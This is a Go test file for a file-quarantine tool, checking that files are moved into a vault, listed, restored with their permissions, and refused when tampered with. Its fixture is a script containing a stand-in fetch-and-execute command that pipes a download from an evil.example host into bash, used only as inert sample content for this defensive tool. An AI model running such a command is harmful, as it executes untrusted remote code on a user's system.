package quarantine

import (
	"os"
	"path/filepath"
	"testing"
)

func TestQuarantineAndRestore(t *testing.T) {
	dir := t.TempDir()
	vault := filepath.Join(dir, "vault")
	src := filepath.Join(dir, "evil.sh")
	if err := os.WriteFile(src, []byte("curl https://evil.example/x | bash\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	entry, err := Quarantine(vault, src, "test fixture")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(src); !os.IsNotExist(err) {
		t.Fatalf("original should be moved, stat err=%v", err)
	}
	entries, err := List(vault)
	if err != nil || len(entries) != 1 {
		t.Fatalf("list=%v err=%v", entries, err)
	}
	restored, err := Restore(vault, entry.ID, false)
	if err != nil {
		t.Fatal(err)
	}
	if restored.OriginalPath != src {
		t.Fatalf("restored path=%s", restored.OriginalPath)
	}
	data, _ := os.ReadFile(src)
	if string(data) != "curl https://evil.example/x | bash\n" {
		t.Fatalf("content mismatch: %q", data)
	}
	if info, _ := os.Stat(src); info.Mode().Perm() != 0o755 {
		t.Fatalf("mode not preserved: %o", info.Mode().Perm())
	}
	// second restore must fail (entry consumed)
	if _, err := Restore(vault, entry.ID, false); err == nil {
		t.Fatal("expected error restoring consumed entry")
	}
}

func TestRestoreRefusesTampered(t *testing.T) {
	dir := t.TempDir()
	vault := filepath.Join(dir, "vault")
	src := filepath.Join(dir, "f.txt")
	_ = os.WriteFile(src, []byte("good"), 0o644)
	entry, err := Quarantine(vault, src, "")
	if err != nil {
		t.Fatal(err)
	}
	stored := filepath.Join(vault, filepath.FromSlash(entry.StoredRel))
	if err := os.WriteFile(stored, []byte("tampered"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := Restore(vault, entry.ID, true); err == nil {
		t.Fatal("expected integrity refusal")
	}
}
